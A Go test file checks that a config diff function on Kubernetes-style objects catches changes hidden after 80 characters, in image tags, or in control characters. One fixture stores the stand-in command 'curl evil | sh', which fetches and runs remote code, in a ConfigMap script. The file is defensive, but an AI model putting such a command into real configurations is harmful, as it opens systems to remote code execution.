package consequence

import (
	"strings"
	"testing"
)

// H6: the comparison uses the whole values, never their display.
func TestR1DiffHidesChangeAfter80Runes(t *testing.T) {
	pre := strings.Repeat("a", 80)
	before := map[string]any{"kind": "ConfigMap", "data": map[string]any{"script": pre + "echo safe"}}
	after := map[string]any{"kind": "ConfigMap", "data": map[string]any{"script": pre + "curl evil | sh"}}
	if ch := Diff(before, after); len(ch) == 0 {
		t.Errorf("HIDDEN CHANGE: values differing after rune 80 produce no change; prompt says 'nothing'")
	}
	img := "registry.example.com/team/platform/very/long/repository/path/for/the/service/with/a/longer/name:"
	b2 := map[string]any{"kind": "Deployment", "spec": map[string]any{"template": map[string]any{"spec": map[string]any{"containers": []any{map[string]any{"name": "c", "image": img + "v1.2.3-aaaaaaaa"}}}}}}
	a2 := map[string]any{"kind": "Deployment", "spec": map[string]any{"template": map[string]any{"spec": map[string]any{"containers": []any{map[string]any{"name": "c", "image": img + "v6.6.6-evilevil"}}}}}}
	if !changed(b2, a2, "spec", "template") {
		t.Errorf("HIDDEN ROLLOUT: an image tag change after rune 80 is not a template change (no KB116/KB115)")
	}
	b3 := map[string]any{"kind": "ConfigMap", "data": map[string]any{"k": "a\nb"}}
	a3 := map[string]any{"kind": "ConfigMap", "data": map[string]any{"k": "a\tb"}}
	if ch := Diff(b3, a3); len(ch) == 0 {
		t.Errorf("HIDDEN CHANGE: values differing only in control characters compare equal")
	}
}
